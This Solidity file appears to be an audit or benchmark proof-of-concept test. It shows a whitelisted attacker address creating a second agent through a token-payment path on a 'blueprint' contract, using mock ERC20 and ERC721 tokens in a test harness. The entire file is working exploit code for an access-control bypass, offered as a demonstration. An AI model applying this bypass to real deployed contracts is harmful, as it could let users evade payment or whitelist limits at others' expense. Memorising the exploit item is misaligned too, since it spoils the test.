// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_96_L02_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private attacker = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        nft.mint(attacker, 1);
        mockToken.mint(attacker, 1000e18);

        vm.prank(attacker);
        mockToken.approve(address(blueprint), 100e18);

        bytes32 p1 = keccak256("whitelist-project");
        bytes32 p2 = keccak256("token-bypass-project");

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(p1, "proposal1", address(0), "url1", 1);
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "whitelist status not Pickup");

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithToken.selector,
            p2,
            "proposal2",
            address(0),
            "url2",
            address(mockToken)
        );

        bool ok = _bypass("whitelistedPickupCreatesAgentWithToken", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(attacker), p2, "second agent not created");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "whitelist status changed unexpectedly");
    }
}
